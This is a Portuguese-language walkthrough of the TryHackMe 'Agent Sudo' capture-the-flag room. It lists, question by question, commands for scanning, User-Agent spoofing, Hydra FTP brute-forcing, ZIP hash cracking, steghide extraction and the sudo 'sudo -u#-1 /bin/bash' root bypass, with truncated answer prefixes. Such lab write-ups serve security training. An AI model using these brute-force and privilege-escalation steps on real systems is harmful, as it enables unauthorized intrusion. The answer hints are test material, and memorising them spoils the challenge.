# Agent Sudo

[Sala na TryHackMe](https://tryhackme.com/room/agentsudoctf) · Challenge · HTTP, FTP, esteganografia e sudo

## Reconhecimento e agente

Inicie apenas a Lab Machine e conecte a Kali local à VPN da mesma região.

### Pergunta 1 - Iniciar máquina

Inicie a Lab Machine pelo painel da sala e confira se o IP da instância foi exibido. Esta etapa não pede texto; clique em **Check**.

Resposta: Sem resposta; clique em **Check**.

### Pergunta 2 - Número de portas abertas

Varra o alvo com `nmap -Pn -sC -sV -p- <IP>` e conte somente as linhas de portas abertas no resultado. Use a varredura completa para não depender das portas padrão.

Resposta: `...`

### Pergunta 3 - Como acessar a página secreta

Leia a página HTTP com `curl -i http://<IP>/` e observe a pista sobre o cabeçalho `User-Agent`. Repita com `curl -A '<LETRA>' http://<IP>/` para cada letra e compare as respostas. Descreva o mecanismo que revelou a página secreta.

Resposta: `use...`

### Pergunta 4 - Nome do agente

Na resposta HTTP obtida com o `User-Agent` correto, leia o nome de agente informado pela página. Copie a grafia exibida; essa conta será usada na etapa FTP.

Resposta: `chr...`

## FTP e arquivos ocultos

### Pergunta 5 - Senha FTP

Com o nome encontrado, teste uma wordlist apenas para essa conta FTP no alvo da sala:

```bash
hydra -l <AGENTE> -P /usr/share/wordlists/rockyou.txt <IP> ftp
```

Confirme a senha com um login `ftp <IP>` e anote o valor apresentado pelo Hydra.

Resposta: `cry...`

### Pergunta 6 - Senha do ZIP

Entre no FTP e baixe o bilhete e as imagens. O bilhete indica que uma senha foi escondida em uma foto. Examine os arquivos com `file` e `binwalk`: um PNG contém um ZIP anexado. Extraia o arquivo, obtenha seu hash e teste a senha com John:

```bash
binwalk -e cutie.png
zip2john <ZIP_EXTRAIDO> > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
john --show zip.hash
```

O resultado de `john --show` é a senha pedida; valide-a abrindo o ZIP.

Resposta: `ali...`

### Pergunta 7 - Senha de esteganografia

O texto dentro do ZIP inclui uma sequência Base64. Decodifique-a para obter a frase usada no JPEG:

```bash
printf '%s' '<TEXTO_BASE64>' | base64 -d
```

Use a frase decodificada como passphrase de `steghide extract -sf cute-alien.jpg` e confirme que o arquivo oculto foi extraído.

Resposta: `Are...`

### Pergunta 8 - Outro agente

Leia o arquivo extraído pelo `steghide`. Ele identifica o segundo agente; copie o nome exatamente como aparece.

Resposta: `jam...`

### Pergunta 9 - Senha SSH

No mesmo arquivo extraído, anote a senha do segundo agente. Confirme-a abrindo `ssh <AGENTE>@<IP>`.

Resposta: `hac...`

### Pergunta 10 - Flag do usuário

Na sessão SSH do segundo agente, liste sua casa com `ls -la ~` e leia a flag com `cat ~/user.txt`. Copie a linha completa.

Resposta: `b03...`

### Pergunta 11 - Incidente da foto

Localize a foto na casa do segundo agente, examine seu conteúdo e faça uma busca reversa da imagem. Compare a foto com os resultados da busca para identificar o incidente histórico pedido pela sala.

Resposta: `Ros...`

## Elevação de privilégios

### Pergunta 12 - CVE de elevação

Na sessão SSH, execute `sudo -l` e `sudo --version`. A regra permite `/bin/bash` como usuários diferentes de root. Pesquise a CVE da versão instalada que permite contornar a exclusão do UID de root e confirme que a versão local é afetada.

Resposta: `CVE...`

### Pergunta 13 - Flag root

Confirme os pré-requisitos antes de testar o desvio:

```bash
sudo -u#-1 /bin/bash
whoami
```

Confirme `whoami` como root e leia `cat /root/root.txt`. Envie a flag completa no campo correspondente.

Resposta: `b53...`

### Pergunta 14 - Nome do agente R

Leia a mensagem final na casa de root e extraia o nome indicado como Agent R. Envie as respostas individualmente, confirme 100% na sala e encerre a Lab Machine.

Resposta: `Des...`

## Referência complementar

- [Análise técnica de Agent Sudo](https://medium.com/@sagedahmed077/agent-sudo-thm-walkthrough-b65ea624a3bb) — detalha a cadeia entre User-Agent, FTP, binwalk, steghide e sudo.

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
